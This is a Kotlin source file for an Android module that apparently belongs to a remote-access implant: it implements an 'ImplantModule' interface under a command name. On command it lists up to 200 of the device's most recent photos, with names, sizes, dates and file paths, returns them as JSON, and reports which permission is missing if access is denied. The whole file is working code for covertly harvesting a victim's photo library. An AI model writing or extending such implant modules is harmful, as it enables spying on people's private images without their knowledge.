package com.platform.agent.modules

import android.content.Context
import android.os.Build
import android.provider.MediaStore
import org.json.JSONArray
import org.json.JSONObject

object MediaStoreImagesModule : ImplantModule {
    override val commandName = "mediastore_images"

    override fun execute(context: Context, params: JSONObject): JSONObject {
        return try {
            val limit = params.optInt("limit", 40).coerceIn(1, 200)
            val arr = JSONArray()
            val collection = if (Build.VERSION.SDK_INT >= 29) {
                MediaStore.Images.Media.getContentUri(MediaStore.VOLUME_EXTERNAL)
            } else {
                MediaStore.Images.Media.EXTERNAL_CONTENT_URI
            }
            val projection = arrayOf(
                MediaStore.Images.Media._ID,
                MediaStore.Images.Media.DISPLAY_NAME,
                MediaStore.Images.Media.SIZE,
                MediaStore.Images.Media.DATE_ADDED,
                MediaStore.Images.Media.MIME_TYPE,
                MediaStore.Images.Media.WIDTH,
                MediaStore.Images.Media.HEIGHT,
                MediaStore.Images.Media.DATA
            )
            context.contentResolver.query(
                collection, projection, null, null,
                MediaStore.Images.Media.DATE_ADDED + " DESC"
            )?.use { c ->
                var n = 0
                val iId = c.getColumnIndexOrThrow(MediaStore.Images.Media._ID)
                val iName = c.getColumnIndexOrThrow(MediaStore.Images.Media.DISPLAY_NAME)
                val iSize = c.getColumnIndexOrThrow(MediaStore.Images.Media.SIZE)
                val iAdded = c.getColumnIndexOrThrow(MediaStore.Images.Media.DATE_ADDED)
                val iMime = c.getColumnIndexOrThrow(MediaStore.Images.Media.MIME_TYPE)
                val iW = c.getColumnIndex(MediaStore.Images.Media.WIDTH)
                val iH = c.getColumnIndex(MediaStore.Images.Media.HEIGHT)
                val iData = c.getColumnIndex(MediaStore.Images.Media.DATA)
                while (c.moveToNext() && n < limit) {
                    arr.put(
                        JSONObject()
                            .put("id", c.getLong(iId))
                            .put("name", c.getString(iName) ?: "")
                            .put("size", c.getLong(iSize))
                            .put("date_added", c.getLong(iAdded))
                            .put("mime", c.getString(iMime) ?: "image/*")
                            .put("width", if (iW >= 0) c.getInt(iW) else 0)
                            .put("height", if (iH >= 0) c.getInt(iH) else 0)
                            .put("path", if (iData >= 0) c.getString(iData) ?: "" else "")
                    )
                    n++
                }
            }
            JSONObject().put("ok", true).put("count", arr.length()).put("images", arr)
        } catch (ex: SecurityException) {
            JSONObject().put("ok", false).put("error", "permission_denied").put("hint", "READ_MEDIA_IMAGES / READ_EXTERNAL_STORAGE")
        } catch (ex: Exception) {
            JSONObject().put("ok", false).put("error", ex.message ?: "mediastore_images_failed")
        }
    }
}
